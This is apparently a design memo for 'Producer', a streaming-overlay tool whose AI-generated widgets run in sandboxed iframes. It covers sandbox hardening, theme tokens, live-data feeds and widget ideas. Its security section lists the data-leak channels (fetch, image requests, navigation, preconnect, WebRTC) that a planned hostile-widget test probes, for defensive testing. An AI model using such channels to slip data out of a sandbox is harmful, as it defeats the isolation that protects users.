- Swallowed runtime errors: without an error channel the model cannot repair.
- Third-party CDNs inside "local" tools (LibreChat's Tailwind and bundler) break offline use.
- Fonts loading after measurement throw off text fitting (fitty) — measure after `document.fonts.ready`.
- AGPL/GPL is common in this niche (Firebot, SSN, OGraf Studio, NoaCG, Kinetra, IROS, curses, UChat, Overlayed, Tuna, Waveform, obs-web, ontime, jChat). Study only.
- Iframes eat pointer events; an editor must cover them.

### Answers to the open questions

**(1) Free HTML or a component schema?** The field is split by purpose. Chat/agent products that must be safe and consistent chose catalogs (json-render, A2UI, Thesys OpenUI, Tambo). Products whose value is bespoke visuals chose free HTML in a sandbox (Claude Artifacts, LibreChat, wandb OpenUI, MCP Apps "open-ended"). Broadcast graphics chose the hybrid: free HTML **with a manifest** declaring data, knobs and actions. Recommended for Producer: keep free HTML from Opus, and make the designer also return
- `knobs`: `{ name: {type: color|number|select|toggle|text, label, default, min, max, step, unit, group} }`, each used in the HTML only as `var(--k-name)` (numbers with a unit via `calc(var(--k-pad) * 1px)`);
- `data_schema`: JSON Schema replacing prose `data_notes` (keep a one-line note per key in `description`);
- `actions`: named reactions the script implements in `function react(name, payload)`.
A knob change is then `postMessage({type:"knobs", values})` → `root.style.setProperty`, instant and free; Haiku maps "make the flame purple" / "less padding" to a knob edit and only escalates to Opus when no knob fits. Record which knob requests failed to match — that is the learning signal for which knobs the designer should expose next time. Optional second tier later: a small native catalog for plain widgets.

**(2) Strongest practical sandbox inside an OBS browser source, and common holes.** Keep `sandbox="allow-scripts"` only, `srcdoc`, meta CSP first in `<head>`. Add:
- `Content-Security-Policy: frame-src 'none'` as a response **header** on `/overlay` and `/panel` (the missing piece);
- to the frame's meta CSP: `object-src 'none'`, `worker-src 'none'`, `manifest-src 'none'` (mostly implied by `default-src 'none'`; restating costs nothing);
- a broader `allow` list denying camera, microphone, geolocation, display-capture, clipboard, autoplay, fullscreen, and a `Permissions-Policy` header on the parent;
- OBS Browser Source page permissions at the lowest level, and a one-off test of `window.obsstudio` inside the frame;
- host-side hygiene: tear down and rebuild the frame if it ever reports `ready` twice or stops answering; cap message rate and sizes (already clamped); a watchdog for a widget that pegs the CPU (`requestAnimationFrame` heartbeat from the bridge; if it stalls, replace the frame with the previous design);
- a Playwright test in `tests/` that loads a hostile widget (tries `location.href`, meta refresh, `fetch`, `new Image().src`, `<link rel=preconnect>`, WebRTC, audio) against a local catcher and asserts zero requests. Others' residual list: WebRTC/STUN, preconnect, dns-prefetch.
Common holes seen: self-navigation; `allow-same-origin`; trusting messages by `"null"` origin without checking `event.source` (Producer checks source — good); posting with `"*"` to a frame that may have navigated; meta CSP placed after content; external bundler/CDN hosts.

**(3) Wiring generated widgets to live data safely.** Pattern across OGraf, MCP Apps and json-render: the widget never fetches; it **declares** what it needs and the host pushes validated values. For Producer: add `feeds` to the design, chosen from a fixed list the server implements (`discord.voices`, `dota.match`, `chat.featured`, `trades.summary`, `timer.<id>`…), each with a published JSON Schema that the designer prompt includes. The server validates and trims every payload (string lengths, array lengths, numbers finite) and sends `{type:"feed", name, value, rev}`; text reaches the DOM only via `textContent` (already required). Because chat and Discord text is other people's data, this also keeps it "data only": it can change what a widget displays and nothing else. Never route private values (balances, keys) through any feed; enforce by whitelist of fields per feed rather than by blacklist.

**(4) Libraries for drag-to-place.** Moveable (vanilla build, MIT) for handles, snapping, bounds and guidelines; optionally Selecto for box-select. Background: OBS program screenshot refreshed about once a second (obs-web does 1 fps), scaled to the panel. Draw proxy rectangles from the `rects` the overlay already reports, so no iframes are in the editor and nothing can be mis-clicked. Keep an optimistic local position during the drag and send one placement action on release, tagged with the state revision. Show ghost placeholders for hidden widgets. Arrow keys = 1 px nudges, Shift = 10 px. interact.js is the lighter fallback if Moveable's look does not suit.

**(5) Theme structure for "make everything red tonight".** Three layers, DTCG-shaped so it is ordinary JSON:
- *Primitive*: raw palette values.
- *Semantic* (the only names widgets may use): `--accent`, `--accent-2`, `--danger`, `--surface`, `--surface-2`, `--edge`, `--text`, `--text-dim`, `--radius`, `--border-w`, `--shadow`, `--font-display`, `--motion` (0–1 scale for how much things move). Producer's current `--green`, `--red`, `--green-deep`… are colour-named, which is why a red theme would read wrongly; alias the old names to the new ones for existing designs.
- *Per-widget knobs*, which default to semantic tokens (`--k-flame-color: var(--accent)`), so an untouched knob follows the theme and a touched one keeps its override.
A theme is a small JSON file of semantic values (a DTCG "modifier context"). Applying it = set the variables on the overlay `:root` and post `{type:"theme", vars}` into every frame (MCP Apps' `host-context-changed`). Saved themes are files in `data/`. Theme generation from a phrase is a cheap structured-output call (as compact-chat-overlay does); check each text/background pair for contrast before applying. Add a designer-prompt rule and a lint: no literal colours in generated CSS outside knob defaults.

**(6) Widget ideas common elsewhere that Producer lacks.**
Event and chat: alert queue (follow/sub/raid/cheer) with non-overlapping playback; featured chat message; emote wall; chat-driven "starting soon" scene; ticker/marquee; hype/activity meter; credits roll at stream end (from the recap data); giveaway/queue/waitlist; latest follower/sub label; channel-point style predictions board.
Self and squad: PNG avatar per Discord speaker that lights/bounces when talking (Producer already has the loudness data); now-playing; heart-rate; key/controller display; webcam frame; socials rotator; clock/date/stream uptime; lower third with name + line; quote card.
Dota: draft and minimap anti-snipe masks, MMR/rank goal with session W-L, Roshan/Aegis timers from GSI, automatic predictions and highlight markers (DotaStreamKit).
Markets: watchlist ticker tape, session curve.
Production: instant-replay picture-in-picture, countdown that switches scene at zero, "preview then take" for cards, pre-flight check panel, caption strip with typing effect, audio spectrum (via a native OBS plugin, not a widget).

### Feature ideas not yet in Producer's plan
- **Error and health channel from widgets** (errors, overflow, min font size, heartbeat) with automatic rollback to the previous look.
- **Multi-state preview** at approval time: the panel shows the design at 3–4 data states side by side.
- **Variants**: screenshot-to-code generates several candidates per request; for new widgets Producer could offer two looks to pick from (doubles cost; owner decision) — and the pick feeds the taste memory.
- **Enter/exit/reaction lifecycle** with `skipAnimation`, so reconnects and undo are silent.
- **Scene awareness inside the overlay** via `obsSceneChanged`, for instant and offline per-scene layouts.
- **Close-up self-check** from the browser source screenshot, cropped and downscaled to one vision tile, gated by a pixel diff so unchanged widgets cost nothing.
- **Automatic placement**: when a widget is shown with no place yet, greedy candidate search over the nine slots plus offsets, scoring overlap with other widgets and with learned keep-out zones (minimap, face cam) — deterministic, free, and explainable; the watcher then only confirms.
- **Text fit as a host service**: bridge helper `fit(el, {min, max})` (fitty-style) available to every widget, so long names do not overflow.
- **A shared helper library injected into the frame** (like `FRAME_STYLE` today): `tween(el, …)`, `flash()`, `shake()`, `countTo()`, confetti on a contained canvas — so designs get consistent reactions without each writing its own animation code, and "less motion" becomes one token.
- **Export a widget as an OGraf package** for the owner's friends or other tools (later, optional).

### Suggested order of adoption (smallest first)
1. `frame-src 'none'` header + hostile-widget test + OBS page-permission check.
2. Bridge error/overflow reporting; stop swallowing `render()` exceptions; one auto-repair turn.
3. Semantic theme tokens + `theme` message; saved themes.
4. Knobs schema in the design output + panel knob controls + Haiku knob routing.
5. Data schema + feeds registry for live-data widgets; actions/reactions.
6. Drag-to-place with Moveable over a 1 fps screenshot.
7. Close-up review via browser-source screenshot; multi-state preview.

Items needing the owner's decision before building: installing Playwright's Chromium for tests on their PC (not needed if tests only run in the cloud); offering two design variants (cost); running Social Stream Ninja or LocalVocal alongside (new installs, GPL tools used as separate programs).
